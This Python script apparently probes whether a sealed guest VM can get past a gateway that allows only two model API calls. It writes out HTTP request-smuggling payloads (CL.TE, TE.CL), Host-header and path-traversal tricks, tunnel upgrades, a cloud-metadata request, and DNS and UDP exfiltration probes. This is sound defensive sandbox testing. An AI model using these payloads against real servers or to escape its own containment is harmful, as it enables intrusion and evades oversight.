# A sealed guest tries every way to the host and past the model's two calls:
# upgrades and tunnels, confused request lines and Host headers, path and
# method tricks on the model's name, request smuggling toward the model
# server, TLS, other ports and addresses, UDP, ICMP and IPv6.
import subprocess

from probelib import *

DENIED, REFUSED, MODEL_OK, ANY = "denied", "refused", "model", "any"
CAN = CANARY

print("--- baseline")
raw("the model list", req("GET /v1/models HTTP/1.1", MODEL), MODEL_OK, wait=5)
curl("the model list with curl", MODEL_OK, f"http://{MODEL}/v1/models")
raw("the canary by address", req("GET /c1 HTTP/1.1", f"127.0.0.1:{CAN}"), REFUSED)

print("--- WebSocket, upgrades, CONNECT")
WS = "Upgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
raw("WebSocket upgrade to the canary", f"GET /ws1 HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\n{WS}\r\n")
raw("WebSocket upgrade to a public host", f"GET /ws2 HTTP/1.1\r\nHost: example.com\r\n{WS}\r\n")
raw("WebSocket upgrade to the model, /slots", f"GET /slots HTTP/1.1\r\nHost: {MODEL}\r\n{WS}\r\n")
raw("WebSocket upgrade to the model, /v1/models", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n{WS}\r\n")
raw("CONNECT to the canary", f"CONNECT 127.0.0.1:{CAN} HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\n\r\n", DENIED)
raw("CONNECT to the model server", f"CONNECT 127.0.0.1:{UP} HTTP/1.1\r\nHost: 127.0.0.1:{UP}\r\n\r\n", DENIED)
raw("HTTP/2 with prior knowledge", b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
raw("h2c upgrade on the model's name", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\n\r\n")

print("--- request line and Host confusion")
raw("absolute URI to the canary, Host the model", req(f"GET http://127.0.0.1:{CAN}/abs1 HTTP/1.1", MODEL))
raw("absolute URI to the model, Host the canary", req(f"GET http://{MODEL}/v1/models HTTP/1.1", f"127.0.0.1:{CAN}"))
raw("absolute URI to the model server's /slots", req(f"GET http://127.0.0.1:{UP}/slots HTTP/1.1", MODEL))
raw("two Host headers: model, canary", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\nHost: 127.0.0.1:{CAN}\r\nConnection: close\r\n\r\n")
raw("two Host headers: canary, model", f"GET /v1/models HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\nHost: {MODEL}\r\nConnection: close\r\n\r\n")
raw("Host model@canary", req("GET /v1/models HTTP/1.1", f"{MODEL}@127.0.0.1:{CAN}"))
raw("Host canary#@model", req("GET /v1/models HTTP/1.1", f"127.0.0.1:{CAN}#@{MODEL}"))
raw("Host with the model server's port", req("GET /slots HTTP/1.1", f"{MODEL}:{UP}"))
raw("X-Forwarded-Host canary", req("GET /v1/models HTTP/1.1", MODEL, f"X-Forwarded-Host: 127.0.0.1:{CAN}\r\n"))
raw("no Host header at all", "GET /v1/models HTTP/1.1\r\nConnection: close\r\n\r\n")
raw("HTTP/1.0 without Host", "GET /slots HTTP/1.0\r\n\r\n")
raw("pipelined: model call, then the canary", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n\r\nGET /pipe HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\nConnection: close\r\n\r\n")
raw("pipelined: model call, then /slots", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n\r\nGET /slots HTTP/1.1\r\nHost: {MODEL}\r\nConnection: close\r\n\r\n")

print("--- paths and methods on the model's name")
for p in ["/v1/models/../../slots", "/v1/models%2f..%2f..%2fslots", "/v1/models/..%2f..%2fslots", "/v1/models;/../slots",
          "/v1/models?x=/../../slots", "/V1/MODELS", "//v1/models", "/v1//models", "/v1/models/", "/v1/models%00",
          "/v1/models\\..\\..\\slots", "/./v1/models", "/slots/../v1/models", "/slots%2f..%2fv1/models",
          "/v1/models#/../slots", "/v1/models /slots", "/slots\t/v1/models", "*", "/health", "/props", "/slots", "/"]:
    raw(f"GET {p!r}", req(f"GET {p} HTTP/1.1", MODEL))
for m in ["get", "POST", "PUT", "DELETE", "OPTIONS", "HEAD", "PATCH", "TRACE", "GET\t"]:
    raw(f"method {m!r} on /v1/models", req(f"{m} /v1/models HTTP/1.1", MODEL, "Content-Length: 0\r\n"))
raw("POST /v1/chat/completions with a method override", req("POST /v1/chat/completions HTTP/1.1", MODEL, "X-HTTP-Method-Override: DELETE\r\nContent-Type: application/json\r\nContent-Length: 2\r\n", "{}"))
raw("GET /v1/chat/completions", req("GET /v1/chat/completions HTTP/1.1", MODEL))

print("--- smuggling toward the model server")


def post(extra, body):
    return f"POST /v1/chat/completions HTTP/1.1\r\nHost: {MODEL}\r\nContent-Type: application/json\r\n{extra}\r\n{body}"


SM = "GET /slots HTTP/1.1\r\nHost: x\r\n\r\n"
raw("CL.TE", post(f"Content-Length: {6 + len(SM)}\r\nTransfer-Encoding: chunked\r\n", "0\r\n\r\n" + SM + "\r\n"))
raw("TE.CL", post("Transfer-Encoding: chunked\r\nContent-Length: 4\r\n", f"{len(SM):x}\r\n{SM}\r\n0\r\n\r\n"))
raw("Transfer-Encoding: xchunked", post("Transfer-Encoding: xchunked\r\nContent-Length: 2\r\n", "{}" + SM))
raw("Transfer-Encoding with a space before the colon", post("Transfer-Encoding : chunked\r\nContent-Length: 2\r\n", "{}" + SM))
raw("two Content-Lengths", post(f"Content-Length: 2\r\nContent-Length: {2 + len(SM)}\r\n", "{}" + SM))
raw("Content-Length shorter than the body", post("Content-Length: 2\r\n", "{}" + SM))
raw("bare LF line endings", "POST /v1/chat/completions HTTP/1.1\nHost: model.gateway\nContent-Length: 2\n\n{}" + SM)
raw("obs-fold header", post("Content-Length: 2\r\nX-A: a\r\n Transfer-Encoding: chunked\r\n", "{}" + SM))
raw("encoded CRLF in the path", req("GET /v1/models%0d%0aX-Injected:%201 HTTP/1.1", MODEL))
raw("CRLF in a header value", req("GET /v1/models HTTP/1.1", MODEL, "X-A: a\rGET /slots HTTP/1.1\r\n"))
B = '{"model":"x","messages":[{"role":"user","content":"hi"}],"id_slot":0}'
raw("a JSON body that names a slot", post(f"Content-Length: {len(B)}\r\n", B), MODEL_OK, wait=5)

print("--- held connections (the second request on a socket is its own)")


def convo(name, parts, wait=2):
    try:
        s = socket.create_connection(("192.0.2.1", 80), timeout=5)
    except Exception as e:
        emit(name, ANY, 0, f"{type(e).__name__}: {e}")
        return
    out = []
    for p in parts:
        try:
            s.sendall(p.encode())
        except Exception as e:
            out.append(f"<send failed: {e}>")
            break
        s.settimeout(wait)
        buf = b""
        try:
            while True:
                d = s.recv(4096)
                if not d:
                    buf += b"<EOF>"
                    break
                buf += d
        except Exception:
            pass
        out.append(buf[:300].decode("latin1"))
    s.close()
    emit(name, ANY, 0, "", " || ".join(out))


convo("WebSocket on an allowed path, then raw /slots, then the canary", [f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n{WS}\r\n", f"GET /slots HTTP/1.1\r\nHost: {MODEL}\r\n\r\n", f"GET /c9 HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\n\r\n"])
convo("WebSocket on the chat path, then raw /slots", [f"GET /v1/chat/completions HTTP/1.1\r\nHost: {MODEL}\r\n{WS}\r\n", f"GET /slots HTTP/1.1\r\nHost: {MODEL}\r\n\r\n"])
convo("keep-alive: model call, /slots, model call", [f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n\r\n", f"GET /slots HTTP/1.1\r\nHost: {MODEL}\r\n\r\n", f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n\r\n"])
convo("keep-alive: model call, then the canary", [f"GET /v1/models HTTP/1.1\r\nHost: {MODEL}\r\n\r\n", f"GET /c10 HTTP/1.1\r\nHost: 127.0.0.1:{CAN}\r\n\r\n"])
BB = '{"x":1}'
convo("POST with a smuggled suffix in one write", [f"POST /v1/chat/completions HTTP/1.1\r\nHost: {MODEL}\r\nContent-Type: application/json\r\nContent-Length: {len(BB)}\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /slots HTTP/1.1\r\nHost: {MODEL}\r\n\r\n"])
convo("Expect: 100-continue, then the body", [f"POST /v1/chat/completions HTTP/1.1\r\nHost: {MODEL}\r\nContent-Type: application/json\r\nContent-Length: {len(BB)}\r\nExpect: 100-continue\r\n\r\n", BB])

print("--- TLS")
raw("TLS to the model's name, /v1/models", req("GET /v1/models HTTP/1.1", MODEL), port=443, tls=MODEL, wait=5)
raw("TLS to the model's name, Host the canary", req("GET /t1 HTTP/1.1", f"127.0.0.1:{CAN}"), port=443, tls=MODEL)
raw("TLS to the model's name, /slots", req("GET /slots HTTP/1.1", MODEL), port=443, tls=MODEL)
raw("TLS named example.com, Host the model", req("GET /v1/models HTTP/1.1", MODEL), port=443, tls="example.com")
raw("TLS without a name", req("GET /v1/models HTTP/1.1", MODEL), port=443, tls="")
curl("HTTPS to a public site", REFUSED, "https://example.com/")
curl("HTTPS to the model's name, /slots", REFUSED, f"https://{MODEL}/slots")

print("--- other ports and addresses")
for host, port in [(GW, CAN), (GW, 22), (GW, 53), (GW, UP), (GW, 80), (GW, 443), ("192.168.127.2", 80), (LAN, CAN), (LAN, UP),
                   ("127.0.0.1", CAN), ("127.0.0.1", UP), ("1.1.1.1", 8443), ("192.0.2.1", 8080), ("10.0.2.2", CAN), ("172.17.0.1", CAN)]:
    raw(f"HTTP on {host}:{port}, Host the canary", req("GET /o HTTP/1.1", f"127.0.0.1:{CAN}"), DENIED, host=host, port=port, wait=2)
raw("an SSH banner to 1.1.1.1:22", b"SSH-2.0-OpenSSH_9.0\r\n", DENIED, host="1.1.1.1", port=22, wait=2)
raw("plain bytes to 1.1.1.1:443", b"hello\n", DENIED, host="1.1.1.1", port=443, wait=2)
curl("a public site by address", REFUSED, "http://1.1.1.1/")
curl("the host's loopback, ssh port", DENIED, "http://127.0.0.1:22/")
curl("the model server by address", DENIED, f"http://127.0.0.1:{UP}/v1/models")
curl("the model server by the gateway's address", DENIED, f"http://{GW}:{UP}/v1/models")
curl("cloud metadata", DENIED, "http://169.254.169.254/latest/meta-data/")
curl("example.com with Host the model's name", ANY, "http://example.com/v1/models", "-H", f"Host: {MODEL}")
curl("example.com with Host the model, /slots", DENIED, "http://example.com/slots", "-H", f"Host: {MODEL}")

print("--- UDP, ICMP, DNS, IPv6")
udp("UDP to the gateway, canary port", DENIED, GW, CAN, b"hello-udp")
udp("UDP to the host's address, canary port", DENIED, LAN, CAN, b"hello-udp")
udp("UDP to the host's loopback, canary port", DENIED, "127.0.0.1", CAN, b"hello-udp")
udp("UDP to 1.1.1.1:9999", DENIED, "1.1.1.1", 9999, b"hello")
q = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01"
udp("a DNS question to 8.8.8.8:53 (answered by the host's stand-in)", ANY, "8.8.8.8", 53, q)
udp("a DNS question to 8.8.8.8:5353", DENIED, "8.8.8.8", 5353, q)
udp("bytes that are not DNS to 8.8.8.8:53", DENIED, "8.8.8.8", 53, b"exfil-secret-data-not-dns")
udp("NTP to 17.253.0.1:123", DENIED, "17.253.0.1", 123, b"\x1b" + b"\0" * 47)
# The host's network stack answers every echo request itself, at once, to
# any address, even one no network routes: nothing leaves, so a reply here
# says nothing about the outside. The test checks that the reply comes from
# the stack: a documentation address that answers cannot be real.
for host in ["1.1.1.1", "192.0.2.77", GW, LAN]:
    ping = subprocess.run(f"ping -c 1 -W 2 {host}", shell=True, capture_output=True, text=True).stdout
    emit(f"ping {host} (the host's stack answers, nothing leaves)", ANY, 0, "", ping[-200:], note="answered" if "bytes from" in ping else "silent")
txt = subprocess.run("nslookup -type=txt secret-data.example.com 2>&1", shell=True, capture_output=True, text=True).stdout
emit("a DNS TXT question (a tunnel would need an answer)", ANY, 0, "", txt[-300:])
a = subprocess.run("nslookup example.com 2>&1", shell=True, capture_output=True, text=True).stdout
emit("DNS answers are the host's stand-ins, not real addresses", ANY, 0, "", a[-300:], note="198.19." in a and "synthetic" or "not synthetic")
try:
    s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(("2606:4700:4700::1111", 80))
    s.sendall(req("GET / HTTP/1.1", "one.one.one.one").encode())
    out = s.recv(200)
    emit("IPv6 TCP to a public address", DENIED, parse_status(out), "", out)
except Exception as e:
    emit("IPv6 TCP to a public address", DENIED, 0, f"{type(e).__name__}: {e}")
